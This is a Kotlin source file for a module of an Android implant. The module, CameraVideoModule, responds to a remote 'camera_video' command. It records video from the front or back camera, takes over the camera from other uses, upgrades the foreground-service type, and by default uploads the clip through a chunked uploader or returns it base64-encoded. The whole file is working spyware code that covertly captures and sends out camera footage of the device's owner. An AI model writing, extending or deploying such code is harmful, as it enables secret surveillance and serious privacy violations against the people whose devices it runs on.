package com.platform.agent.modules

import android.content.Context
import android.content.pm.ServiceInfo
import androidx.camera.core.CameraSelector
import androidx.camera.lifecycle.ProcessCameraProvider
import androidx.camera.video.FileOutputOptions
import androidx.camera.video.Quality
import androidx.camera.video.QualitySelector
import androidx.camera.video.Recorder
import androidx.camera.video.Recording
import androidx.camera.video.VideoCapture
import androidx.camera.video.VideoRecordEvent
import androidx.core.content.ContextCompat
import androidx.lifecycle.Lifecycle
import androidx.lifecycle.LifecycleOwner
import androidx.lifecycle.LifecycleRegistry
import com.platform.agent.core.Const
import com.platform.agent.core.CryptoLayer
import com.platform.agent.core.Logx
import com.platform.agent.core.Threading
import com.platform.agent.net.ChunkedUploader
import com.platform.agent.service.ImplantService
import kotlinx.coroutines.launch
import org.json.JSONObject
import java.io.File
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicReference

object CameraVideoModule : ImplantModule {
    @Volatile
    private var activeRecording: Recording? = null

    override val commandName = "camera_video"

    override fun execute(context: Context, params: JSONObject): JSONObject {

        ModulePermissions.requireCamera(context)?.let { return it }
        val durationSec = params.optInt("duration_sec", 10).coerceIn(1, Const.DEFAULT_RECORD_DURATION_SEC * 2)
        val facing = params.optString("facing", "back").lowercase()
        val autoUpload = params.optBoolean("upload", true)
        val includeBytes = params.optBoolean("include_bytes", false)

        if (!CameraLock.acquireOrPreempt("video", waitMs = 3000L, preemptStream = true)) {
            return JSONObject()
                .put("ok", false)
                .put("error", "camera_busy")
                .put("holder", CameraLock.currentHolder() ?: "unknown")
        }

        try {
            return doRecord(context, durationSec, facing, autoUpload, includeBytes)
        } finally {
            // The recording's Finalize/stop paths also release; double-release is safe.
            CameraLock.release("video")
        }
    }

    private fun doRecord(
        context: Context,
        durationSec: Int,
        facing: String,
        autoUpload: Boolean,
        includeBytes: Boolean,
    ): JSONObject {
        val videoDir = File(context.cacheDir, "recordings").apply { if (!exists()) mkdirs() }
        val outputFile = File(videoDir, "clip_${System.currentTimeMillis()}.mp4")

        ImplantService.instance?.upgradeFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
        val mainExecutor = ContextCompat.getMainExecutor(context)
        val done = CountDownLatch(1)
        val errorRef = AtomicReference<String?>(null)

        mainExecutor.execute {
            try {
                val future = ProcessCameraProvider.getInstance(context)
                future.addListener({
                    try {
                        val provider = future.get()
                        val lifecycle = VideoLifecycleOwner().also { it.markResumed() }
                        val recorder = Recorder.Builder()
                            .setQualitySelector(QualitySelector.from(Quality.HD))
                            .build()
                        val videoCapture = VideoCapture.withOutput(recorder)
                        val selector = if (facing == "front") {
                            CameraSelector.DEFAULT_FRONT_CAMERA
                        } else {
                            CameraSelector.DEFAULT_BACK_CAMERA
                        }

                        provider.unbindAll()
                        provider.bindToLifecycle(lifecycle, selector, videoCapture)

                        val outputOptions = FileOutputOptions.Builder(outputFile).build()
                        val recording = videoCapture.output
                            .prepareRecording(context, outputOptions)
                            .start(mainExecutor) { event ->
                                if (event is VideoRecordEvent.Finalize) {
                                    try {
                                        provider.unbindAll()
                                        lifecycle.markDestroyed()
                                    } catch (_: Exception) {}
                                    if (event.hasError()) {
                                        errorRef.set(event.cause?.message ?: "video_finalize_error")
                                    }
                                    activeRecording = null
                                    ImplantService.instance?.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
                                    CameraLock.release("video")
                                    done.countDown()
                                }
                            }

                        activeRecording = recording
                        Threading.backgroundPool.schedule({
                            try {
                                activeRecording?.stop()
                            } catch (ex: Exception) {
                                Logx.w("CameraVideoModule", "stop failed: ${ex.message}")
                                errorRef.set(ex.message ?: "video_stop_failed")
                                activeRecording = null
                                try { provider.unbindAll() } catch (_: Exception) {}
                                ImplantService.instance?.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
                                CameraLock.release("video")
                                done.countDown()
                            }
                        }, durationSec.toLong(), TimeUnit.SECONDS)
                    } catch (ex: Exception) {
                        Logx.e("CameraVideoModule", "start failed", ex)
                        errorRef.set(ex.message ?: "video_start_failed")
                        ImplantService.instance?.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
                        CameraLock.release("video")
                        done.countDown()
                    }
                }, mainExecutor)
            } catch (ex: Exception) {
                errorRef.set(ex.message ?: "video_executor_failed")
                ImplantService.instance?.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
                CameraLock.release("video")
                done.countDown()
            }
        }

        val finished = done.await((durationSec + 15).toLong(), TimeUnit.SECONDS)
        if (!finished) {
            try { activeRecording?.stop() } catch (_: Exception) {}
            activeRecording = null
            ImplantService.instance?.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
            return JSONObject().put("ok", false).put("error", "video_record_timeout")
        }

        val err = errorRef.get()
        if (err != null && (!outputFile.exists() || outputFile.length() == 0L)) {
            return JSONObject().put("ok", false).put("error", err)
        }
        if (!outputFile.exists() || outputFile.length() == 0L) {
            return JSONObject().put("ok", false).put("error", "video_empty_file")
        }

        if (autoUpload) {
            Threading.appScope.launch(Threading.ioDispatcher) {
                try {
                    ChunkedUploader.uploadFile(context, outputFile, "video/mp4")
                } catch (ex: Exception) {
                    Logx.w("CameraVideoModule", "upload failed: ${ex.message}")
                }
            }
        }

        val result = JSONObject()
            .put("ok", true)
            .put("recording", false)
            .put("duration_sec", durationSec)
            .put("output_path", outputFile.absolutePath)
            .put("bytes", outputFile.length())
            .put("mime_type", "video/mp4")
            .put("filename", outputFile.name)
            .put("pending", outputFile.length() > 12L * 1024L * 1024L)
            .put("upload_started", autoUpload)

        // Original had a nested "if <= 3MB { if <= 12MB {...} }" where the
        // inner condition could never be false. Keep the intended behavior:
        // attach inline only when include_bytes is requested and it's small.
        if (includeBytes && outputFile.length() <= 12L * 1024L * 1024L) {
            try {
                result.put("video_b64", CryptoLayer.b64Encode(outputFile.readBytes()))
                result.put("pending", false)
            } catch (_: Exception) {}
        }
        return result
    }

    private class VideoLifecycleOwner : LifecycleOwner {
        private val registry = LifecycleRegistry(this)
        override val lifecycle: Lifecycle get() = registry
        fun markResumed() { registry.currentState = Lifecycle.State.RESUMED }
        fun markDestroyed() { registry.currentState = Lifecycle.State.DESTROYED }
    }
}
